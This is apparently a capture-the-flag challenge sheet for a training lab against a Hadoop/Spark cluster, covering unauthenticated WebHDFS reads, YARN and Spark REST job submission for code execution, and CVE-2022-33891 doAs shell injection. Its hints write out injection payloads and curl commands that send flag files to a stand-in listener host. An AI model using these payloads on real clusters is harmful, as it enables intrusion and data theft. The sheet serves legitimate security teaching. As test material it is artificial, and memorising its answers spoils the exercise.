# DataCorp Cluster - Penetration Test
## Big Data Security CTF - Challenge Sheet

**Scenario:**  
You are a red team assessor hired by DataCorp after a tip-off that their Hadoop/Spark cluster may be improperly secured. You've been given network access to the cluster's internal subnet. Your task: demonstrate the impact of their misconfigurations by retrieving four flags.

**Cluster network:** `172.28.0.0/24`  
**Time:** 90 minutes  
**Tools available:** `curl`, `nmap`, `python3`, `nc` (netcat), standard Linux tooling

---

## Getting Started - Reconnaissance

Before tackling specific challenges, map the attack surface:

```bash
# Scan the cluster subnet
nmap -sV -p 8088,9870,50075,8080,8081,4040,6066,7077,2181 172.28.0.0/24

# Or if you're on the Docker host:
nmap -sV -p 8088,9870,50075,8080,8081,4040,6066 localhost
```

The cluster services use internal Docker hostnames. Add them to `/etc/hosts` so redirects and API responses work from your machine:

```bash
echo '127.0.0.1 namenode datanode resourcemanager nodemanager spark-master spark-worker' | sudo tee -a /etc/hosts
```

Answer these questions before proceeding:
- Which ports are open?
- What service/version is on each port?
- What is the first thing you see when you visit `http://localhost:9870` in a browser?
- What is the first thing you see when you visit `http://localhost:8088` in a browser?

---

## Challenge 1 - The Open Warehouse (Easy) ★☆☆☆

**Points:** 100  
**Services:** HDFS / WebHDFS REST API (port 9870)  
**Topic:** Unauthenticated HDFS access

DataCorp stores "internal" data on HDFS. They believe it's safe because "you need to be on the internal network". Prove them wrong - without any credentials.

**Your goal:** Find and read the file `credentials.txt` somewhere in HDFS and retrieve the flag inside it.

**Hints:**
1. WebHDFS has a documented REST API. Start by listing the root directory.
2. The `LISTSTATUS` operation lists a directory. The `OPEN` operation downloads a file.
3. Everything is reachable with `curl`. No Hadoop CLI needed.
4. Explore subdirectories. Corporate sysadmins love `/data/internal/`.
5. `OPEN` returns a redirect to the DataNode. If the hostname in the redirect URL is not reachable, replace it with `localhost` (keeping the port).

**WebHDFS base URL:** `http://localhost:9870/webhdfs/v1`

Submit your flag in the format: `FLAG{...}`

---

## Challenge 2 - Remote Code Execution via YARN (Medium) ★★☆☆

**Points:** 250  
**Services:** YARN ResourceManager REST API (port 8088)  
**Topic:** Unauthenticated YARN application submission → RCE  
**Relevant real-world attacks:** DDG botnet, Rocke Group, Xbash

The YARN ResourceManager accepts job submissions via a REST API. No authentication is required. Your goal is to execute arbitrary commands on the NodeManager and retrieve the flag located at `/opt/datacorp/flag2.txt` on the worker node.

**Your goal:** Use the YARN REST API to run a command that reads `/opt/datacorp/flag2.txt` and exfiltrates it.

**The YARN REST API flow:**

```
POST /ws/v1/cluster/apps/new-application   → get an application-id
POST /ws/v1/cluster/apps                   → submit application with command
GET  /ws/v1/cluster/apps/{appid}/appattempts → check status
GET  /ws/v1/cluster/apps/{appid}           → get logs URL
```

**Hints:**
1. First, get a new application ID: `curl -X POST http://localhost:8088/ws/v1/cluster/apps/new-application`
2. The submission body needs: `application-id`, `am-container-spec.commands.command`, `resource` (memory/vcores), `application-type`
3. The `command` field is executed by the NodeManager as a shell command
4. For exfiltration without a listener: write the flag to HDFS, then read it via WebHDFS (from Challenge 1)
5. Alternatively: use a simple HTTP callback with `curl -d @/opt/datacorp/flag2.txt http://your-listener`
6. Your command runs *inside* the Docker cluster. WebHDFS is at `namenode:50070` internally (not port 9870, which is the host mapping).

**Bonus question:** How does the DDG botnet use this exact technique to install crypto miners?

Submit your flag: `FLAG{...}`

---

## Challenge 3 - Spark REST Submission (Medium) ★★☆☆

**Points:** 250  
**Services:** Spark Master REST API (port 6066)  
**Topic:** Unauthenticated Spark application submission

Spark in standalone mode exposes a REST API for submitting applications. Like YARN, no authentication is required by default.

**Your goal:** Submit a Spark application via the REST API that reads `/opt/datacorp/flag3.txt` and exfiltrates it.

**API endpoint:** `POST http://localhost:6066/v1/submissions/create`

**Hints:**
1. The body needs `action`, `clientSparkVersion`, `mainClass`, `appResource`, `sparkProperties`, and `environmentVariables`
2. Use the included `spark-examples.jar` as the application: `file:///opt/spark/examples/jars/spark-examples_2.12-3.2.1.jar`
3. `sparkProperties` lets you control JVM options for the driver - some JVM flags run shell commands under specific conditions
4. Look up what `-XX:OnOutOfMemoryError` does. What happens if you set `spark.driver.memory` very low?
5. The Spark Worker UI at `http://localhost:8081` shows driver logs (stdout/stderr)
6. Check submission status: `GET http://localhost:6066/v1/submissions/status/{submissionId}`

**Sample submission body skeleton:**
```json
{
  "action": "CreateSubmissionRequest",
  "clientSparkVersion": "3.2.1",
  "mainClass": "org.apache.spark.examples.SparkPi",
  "appResource": "file:///opt/spark/examples/jars/spark-examples_2.12-3.2.1.jar",
  "appArgs": ["1"],
  "environmentVariables": { "SPARK_ENV_LOADED": "1" },
  "sparkProperties": {
    "spark.master": "spark://spark-master:7077",
    "spark.app.name": "audit-job"
  }
}
```

Submit your flag: `FLAG{...}`

---

## Challenge 4 - CVE-2022-33891: Spark UI Shell Injection (Hard) ★★★★

**Points:** 500  
**Services:** Spark Driver UI (port 4040)  
**Topic:** CVE-2022-33891 - `doAs` parameter shell injection  
**CVSS:** 8.8 High - Affected: Spark ≤ 3.0.3, ≤ 3.1.x, ≤ 3.2.1, ≤ 3.3.0

**Background:**  
When `spark.acls.enable=true`, the Spark UI checks whether a user is authorized to view an application. It does this by invoking a shell command with the username from the `doAs` query parameter - **without sanitizing it**.

The vulnerable code path calls something equivalent to:
```bash
bash -c "id -Gn $USER_FROM_DOAS_PARAM"
```

Where `$USER_FROM_DOAS_PARAM` is directly from the HTTP request.

**Your goal:** Exploit the `doAs` injection in the Spark Driver UI (port 4040) to read `/opt/datacorp/flag4.txt`.

**Hints:**
1. Try first with a benign payload to confirm injection: `?doAs=alice` - you should see a 403
2. Try: `` ?doAs=`id` `` - does the response differ?
3. Backtick execution: `` ?doAs=`cat+/opt/datacorp/flag4.txt>/tmp/leaked` ``
4. Encoding: URL-encode backticks as `%60` and spaces as `+`
5. The `/api/v1/applications` endpoint also accepts `doAs`
6. To exfiltrate: start a listener with `nc -lvnp 9999`, then inject `` `curl+-d+@/opt/datacorp/flag4.txt+http://YOUR_IP:9999` ``

**Useful endpoints to try:**
```
http://localhost:4040/jobs/?doAs=PAYLOAD
http://localhost:4040/api/v1/applications?doAs=PAYLOAD
```

**Questions to answer after solving:**
- What is the root cause? (look at `ShellBasedGroupsMappingProvider`)
- Why does enabling a *security* feature (`acls.enable`) create a *new* vulnerability?
- What is the fix? (think: avoid shell entirely, or sanitize, or...)

Submit your flag: `FLAG{...}`

---

## Bonus - Exfiltration Chaining

**Points:** 150 (bonus)

If you've completed Challenge 2 (YARN RCE), answer this:

Using ONLY curl commands and the vulnerabilities found above, describe a **complete attack chain** that:
1. Starts from no access
2. Exfiltrates the HR employee data from HDFS (`/data/hr/employees.csv`)
3. Achieves command execution on a cluster node
4. Does not require any additional tooling beyond curl and bash

Write a shell script that automates the full chain.

---

## Scoreboard

| Challenge | Points | Status |
|---|---|---|
| 1 - Open Warehouse | 100 | |
| 2 - YARN RCE | 250 | |
| 3 - Spark REST | 250 | |
| 4 - CVE-2022-33891 | 500 | |
| Bonus - Chain | 150 | |
| **Total** | **1250** | |
